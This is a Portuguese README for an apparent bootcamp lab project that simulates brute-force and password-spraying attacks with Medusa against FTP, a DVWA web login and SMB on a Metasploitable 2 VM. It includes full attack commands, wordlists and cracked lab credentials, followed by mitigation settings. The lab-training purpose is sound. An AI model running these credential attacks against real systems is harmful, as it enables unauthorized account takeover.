# Bootcamp_Santander_Ciberseguranca-2025

## 🔓 Projeto Prático: Simulação de Ataques de Força Bruta com Kali Linux e Medusa

## 📋 Descrição do Projeto
Projeto prático desenvolvido para o desafio da DIO, simulando cenários de ataques de força bruta em ambiente controlado utilizando Kali Linux e ferramentas de segurança.

⚠️ **AVISO LEGAL:** Este projeto é destinado exclusivamente para fins educacionais em ambientes controlados e autorizados.

---

## 🎯 Objetivos Alcançados
- Configuração de ambiente com Kali Linux e Metasploitable 2  
- Ataques de força bruta em FTP, HTTP (DVWA) e SMB  
- Enumeração de usuários com enum4linux  
- Desenvolvimento de scripts de automação  
- Documentação de medidas de mitigação  
- Análise detalhada de resultados  

---

# 🛠️ Configuração do Ambiente

## Máquinas Virtuais Utilizadas

| Componente        | Versão | IP Atribuído      |
|------------------|--------|--------------------|
| Kali Linux        | 2024.2 | 192.168.56.100     |
| Metasploitable 2  | 2      | 192.168.56.101     |
| DVWA              | 1.10   | 192.168.56.101:80  |

---

## Configuração de Rede

```bash
# Rede Host-Only (isolada)
Adaptador 1: NAT (Kali → Internet)
Adaptador 2: Host-Only - 192.168.56.0/24
```

---

## Verificação de Conectividade

```bash
nmap -sV -A 192.168.56.101
```

---

# 🔓 Cenários de Ataque Simulados

---

## 1. Ataque de Força Bruta em FTP

### Wordlist Criada

```text
admin
root
user
test
password
123456
admin123
letmein
welcome
ftp
msfadmin
```

### Comando Medusa

```bash
medusa -h 192.168.56.101 \
  -U wordlists/users.txt \
  -P wordlists/ftp_wordlist.txt \
  -M ftp \
  -t 4 \
  -f \
  -v 6
```

### Resultados
- **Credencial quebrada:** msfadmin:msfadmin  
- **Tempo:** ~2 minutos  
- **Taxa de sucesso:** 2.5%  

---

## 2. Ataque em Formulário Web (DVWA)

### Wordlist Web

```text
admin
password
123456
admin123
letmein
12345
qwerty
```

### Comando Medusa

```bash
medusa -h 192.168.56.101 \
  -u admin \
  -P wordlists/web_passwords.txt \
  -M http \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 2 \
  -f \
  -v 6
```

### Resultados
- **Credencial quebrada:** admin:password  
- **Tempo:** ~1 minuto  
- **Taxa de sucesso:** 10%  

---

## 3. Password Spraying em SMB

### Enumeração de Usuários

```bash
enum4linux -U 192.168.56.101
```

### Wordlist SMB

```text
123456
password
welcome123
msfadmin
Password1
```

### Comando Medusa

```bash
medusa -h 192.168.56.101 \
  -U wordlists/smb_users.txt \
  -P wordlists/smb_spray.txt \
  -M smbnt \
  -t 2 \
  -f \
  -v 6
```

### Resultados
- **Credenciais quebradas:**  
  - msfadmin:msfadmin  
  - user:user  
- **Tempo:** ~3 minutos  
- **Taxa:** 16.7%  

---

# 📈 Resumo dos Resultados

| Serviço        | Protocolo      | Tempo | Tentativas | Sucessos | Taxa   | Credenciais                         |
|----------------|----------------|-------|------------|----------|--------|--------------------------------------|
| FTP            | vsftpd 2.3.4   | 2 min | 40         | 1        | 2.5%   | msfadmin:msfadmin                    |
| HTTP (DVWA)    | Apache 2.2.8   | 1 min | 10         | 1        | 10%    | admin:password                       |
| SMB            | Samba 3.0.20   | 3 min | 12         | 2        | 16.7%  | msfadmin:msfadmin, user:user         |
| **TOTAL**      | -              | 6 min | 62         | 4        | 6.5%   | 4 combinações                        |

---

# 🛡️ Medidas de Mitigação

## 1. Fail2ban para FTP

```bash
sudo apt install fail2ban
sudo nano /etc/fail2ban/jail.local
```

```ini
[vsftpd]
enabled = true
port = ftp
filter = vsftpd
logpath = /var/log/vsftpd.log
maxretry = 3
bantime = 3600
```

---

## 2. Políticas de Senha Fortes

```bash
# /etc/security/pwquality.conf
minlen = 12
dcredit = -1
ucredit = -1
ocredit = -1
lcredit = -1
```

---

## 3. Configuração SSH Segura

```bash
# /etc/ssh/sshd_config
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
MaxAuthTries 3
```

---

# 📁 Estrutura do Repositório

```text
brute-force-simulation/
├── README.md
├── scripts/
│   ├── services_check.sh
│   ├── simple_wordlist.py
│   └── log_parser.sh
├── wordlists/
│   ├── ftp_wordlist.txt
│   ├── web_passwords.txt
│   └── smb_spray.txt
├── images/
│   ├── network_config.png
│   ├── medusa_ftp.png
│   └── dvwa_access.png
└── documentation/
    └── mitigation_guide.md
```

---

# 🚀 Como Reproduzir

## Fase 1: Preparação do Ambiente

```bash
# Importar VMs
VBoxManage import Metasploitable.ova
VBoxManage import Kali-Linux.ova

# Configurar rede
VBoxManage modifyvm "Kali" --nic2 hostonly --hostonlyadapter2 vboxnet0
```

---

## Fase 2: Executar Ataques

```bash
# Verificar serviços
./scripts/services_check.sh 192.168.56.101

# Ataque FTP
medusa -h 192.168.56.101 -U wordlists/users.txt -P wordlists/ftp_wordlist.txt -M ftp -t 4
```

---

# 📝 Scripts Desenvolvidos

## services_check.sh

```bash
#!/bin/bash
TARGET="${1:-192.168.56.101}"
echo "Escaneando serviços em $TARGET"
nmap -sV -p 21,22,80,139,445 --open $TARGET
```

## simple_wordlist.py

```python
#!/usr/bin/env python3
base_words = ["admin", "user", "test", "password"]
suffixes = ["", "123", "1", "2024"]
# Gera combinações automaticamente
```

## log_parser.sh

```bash
#!/bin/bash
# Analisa resultados dos ataques Medusa
grep "SUCCESS" $1
```

---

# 💡 Lições Aprendidas

## Técnicas Ofensivas
- Medusa é eficiente para múltiplos protocolos  
- Enumeração prévia reduz espaço de busca  
- Password Spray é mais efetivo que força bruta cega  
- Threads devem ser ajustadas por protocolo  

## Segurança Defensiva
- Senhas complexas são essenciais  
- Monitoramento contínuo detecta padrões suspeitos  
- Defesa em profundidade é crucial  
- Educação de usuários é primeira linha de defesa  

---

# ⚠️ Considerações Legais
- **CRIME:** Executar estes ataques sem autorização  
- **PERMITIDO:** Apenas em ambientes controlados  
- **LEI:** Lei 12.737/2012 (Carolina Dieckmann – Brasil)

---

# 📞 Contato
Autor: Maisa Reis Araujo  
Data: 23/11/2025  
Projeto: Desafio DIO - Segurança Ofensiva  
Status: Completo e documentado

---

# 🔗 Recursos Úteis
- Kali Linux Documentation  
- Medusa Documentation  
- DVWA Official  
- OWASP Top 10  

⭐ Se este projeto foi útil, deixe uma estrela! ⭐

